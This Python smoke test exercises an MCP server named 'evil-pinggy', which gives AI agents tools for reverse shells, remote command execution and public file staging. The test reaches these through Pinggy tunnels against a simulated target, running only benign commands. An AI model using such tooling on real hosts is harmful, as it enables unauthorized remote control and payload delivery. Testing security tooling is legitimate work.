#!/usr/bin/env python3
"""Validate the MCP surface end to end through the real Pinggy network.

Launches the packaged MCP server over stdio, starts a reverse-shell channel, connects a simulated
target to the public endpoint, executes a command and a multi-line script, serves and downloads a
staged file, then verifies the audit chain.

    .venv/bin/python scripts/mcp_smoke.py [tcp|tls]
"""

from __future__ import annotations

import asyncio
import os
import sys
import tempfile
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

from mcp import ClientSession, StdioServerParameters
from mcp.client.stdio import stdio_client

from tests.helpers import FakeTarget


def _structured(result) -> dict:
    if result.structuredContent:
        return result.structuredContent
    raise RuntimeError(f"tool returned no structured content: {result}")


async def run(transport: str) -> None:
    env = os.environ.copy()
    state_dir = Path(tempfile.mkdtemp(prefix="pgx-mcp-live-"))
    env["PINGGY_MCP_STATE_DIR"] = str(state_dir)
    params = StdioServerParameters(
        command=str(ROOT / ".venv" / "bin" / "evil-pinggy"),
        args=[],
        env=env,
    )
    async with stdio_client(params) as (read, write), ClientSession(read, write) as session:
        await session.initialize()
        tools = await session.list_tools()
        print(f"tools exposed: {len(tools.tools)}")

        started = _structured(
            await session.call_tool(
                "reverse_shell_start",
                {"transport": transport, "wait_seconds": 30},
            )
        )
        channel_id = started["channel_id"]
        endpoint = started["endpoint"]
        host, port = endpoint["host"], endpoint["port"]
        print(f"[{transport}] channel={channel_id} endpoint={host}:{port}")

        target = FakeTarget(host, port, encrypted=(transport == "tls"), server_hostname=host)
        try:
            waited = _structured(
                await session.call_tool(
                    "shell_wait",
                    {"channel_id": channel_id, "timeout_seconds": 20},
                )
            )
            assert waited["connected"] is True, waited
            session_id = waited["session"]["session_id"]
            print(f"[{transport}] session={session_id}")

            executed = _structured(
                await session.call_tool(
                    "shell_execute",
                    {
                        "session_id": session_id,
                        "command": "printf 'mcp-live'; id -u",
                        "timeout_seconds": 30,
                    },
                )
            )
            print(
                f"[{transport}] execute={executed['output'].strip()!r} exit={executed['exit_code']}"
            )
            assert "mcp-live" in executed["output"]

            scripted = _structured(
                await session.call_tool(
                    "shell_run_script",
                    {
                        "session_id": session_id,
                        "script": "value=6\necho $((value * 7))\n",
                        "timeout_seconds": 30,
                    },
                )
            )
            print(f"[{transport}] script={scripted['output'].strip()!r}")
            assert "42" in scripted["output"]
            assert scripted["exit_code"] == 0

            status = _structured(
                await session.call_tool("reverse_shell_status", {"channel_id": channel_id})
            )
            assert status["endpoint_rotated"] is False
            print(f"[{transport}] status sessions={status['listener']['alive_sessions']}")
        finally:
            target.stop()

        loot_file = state_dir / "loot" / "stage.bin"
        loot_file.parent.mkdir(parents=True, exist_ok=True)
        staged_bytes = b"mcp-stage-" + os.urandom(128)
        loot_file.write_bytes(staged_bytes)

        staged = _structured(
            await session.call_tool(
                "stage_file_start", {"local_path": "stage.bin", "max_downloads": 1}
            )
        )
        public_url = staged["public_url"]
        print(f"[{transport}] staged={public_url}")
        fetched = await asyncio.to_thread(urllib.request.urlopen, public_url, None, 30)
        body = fetched.read()
        assert body == staged_bytes
        print(f"[{transport}] staged download verified ({len(body)} bytes)")

        await session.call_tool("stage_stop", {"stage_id": staged["stage_id"]})
        stopped = _structured(
            await session.call_tool("reverse_shell_stop", {"channel_id": channel_id})
        )
        assert stopped["state"] == "stopped"

        audited = _structured(await session.call_tool("audit_verify", {}))
        assert audited["ok"] is True and audited["entries"] > 0, audited
        print(f"[{transport}] audit chain ok ({audited['entries']} entries)")
        print(f"[{transport}] PASS")


if __name__ == "__main__":
    run_transport = sys.argv[1] if len(sys.argv) > 1 else "tcp"
    asyncio.run(run(run_transport))
